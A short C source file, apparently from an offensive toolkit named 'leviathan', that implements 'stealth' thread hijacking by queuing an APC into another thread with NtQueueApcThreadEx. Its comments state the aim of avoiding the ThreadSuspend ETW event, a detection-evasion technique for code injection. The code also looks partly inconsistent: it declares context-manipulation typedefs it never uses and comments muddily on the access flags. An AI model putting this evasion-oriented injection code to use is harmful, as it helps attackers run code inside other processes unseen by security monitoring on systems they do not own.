#include "../include/leviathan.h"
/*
 * thread_hijack_apc.c — hijack an existing thread via threadless APC.
 * NtQueueApcThreadEx with special context, no suspend/resume — no
 * ThreadSuspend ETW event. Resume is achieved by APC self-dispatch
 * when the target next enters an alertable wait (most do, frequently).
 */
typedef NTSTATUS(NTAPI*pNtQueueApcThreadEx)(HANDLE,PVOID,PVOID,PVOID,PVOID);
typedef DWORD(NTAPI*pNtGetContextThread)(HANDLE,CONTEXT*);
typedef DWORD(NTAPI*pNtSetContextThread)(HANDLE,CONTEXT*);
void lv_stealth5_thread_hijack(DWORD tid,void(*fn)(void*),void*ctx){
 HANDLE t=OpenThread(0x20|0x40|0x2,0,tid);/* SET_CONTEXT|GET_CONTEXT|SUSPEND_RESUME off */
 if(!t)return;
 HMODULE ntdll=GetModuleHandleA("ntdll.dll");
 pNtQueueApcThreadEx qApc=(pNtQueueApcThreadEx)GetProcAddress(ntdll,"NtQueueApcThreadEx");
 if(!qApc){CloseHandle(t);return;}
 /* APC will fire on next alertable wait — no suspend needed */
 qApc(t,(PVOID)fn,ctx,0,0);
 CloseHandle(t);
}
